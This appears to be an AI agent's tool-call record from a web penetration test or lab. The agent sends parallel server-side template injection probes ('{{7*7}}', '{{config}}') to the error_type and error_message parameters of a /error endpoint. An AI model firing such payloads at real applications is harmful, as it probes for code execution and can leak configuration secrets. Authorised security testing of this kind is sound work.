# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 并行发送SSTI探测payload到/error的error_type和error_message参数

## Params

```json
{"@action":"tool_compose","human_readable_thought":"并行发送SSTI探测payload到/error的error_type和error_message参数","identifier":"ssti_probe_error_params","tool_compose_payload":"[{\"call_id\":\"ssti_ctrl_baseline\",\"tool_name\":\"do_http_request\",\"call_intent\":\"对照组: GET /error?error_type=error.html\u0026error_message=abc123 检查abc123是否原样回显\",\"depends_on\":[],\"allow_failure\":true},{\"call_id\":\"ssti_arith_msg\",\"tool_name\":\"do_http_request\",\"call_intent\":\"算术探测: GET /error?error_type=error.html\u0026error_message={{7*7}} 检查49是否出现\",\"depends_on\":[],\"allow_failure\":true},{\"call_id\":\"ssti_arith_type\",\"tool_name\":\"do_http_request\",\"call_intent\":\"error_type SSTI: GET /error?error_type={{7*7}}\u0026error_message=test 观察是否被当模板名查找\",\"depends_on\":[],\"allow_failure\":true},{\"call_id\":\"ssti_config\",\"tool_name\":\"do_http_request\",\"call_intent\":\"配置探测: GET /error?error_type=error.html\u0026error_message={{config}} 检查Flask配置对象\",\"depends_on\":[],\"allow_failure\":true}]"}
```

